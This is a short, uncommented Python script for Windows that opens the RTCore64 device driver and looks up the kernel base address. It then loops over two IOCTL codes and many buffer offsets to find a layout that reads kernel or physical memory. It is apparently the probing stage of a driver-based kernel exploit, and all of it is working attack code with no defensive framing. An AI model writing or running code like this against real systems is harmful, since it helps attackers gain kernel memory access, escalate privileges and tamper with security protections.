import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
print("dev", h)
def t(code, addr, aoff, soff):
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, aoff, addr)
    struct.pack_into("<I", buf, soff, 4)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, code, buf, 0x30, buf, 0x30, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[0:0x18]).hex(), bytes(buf[0x18:0x30]).hex()
for code in (0x80002040, 0x8000204C):
    for nm, addr in (("phys", 0x1000), ("kva", kbase)):
        for aoff in (0, 8, 0x10):
            for soff in (0x18, 0x1C, 0x20, 0x10, 0x0C, 0x04):
                ok, err, lo, hi = t(code, addr, aoff, soff)
                if ok or err not in (87,):
                    print(hex(code), nm, "a@%#x s@%#x ->" % (aoff, soff), ok, err, lo, hi)
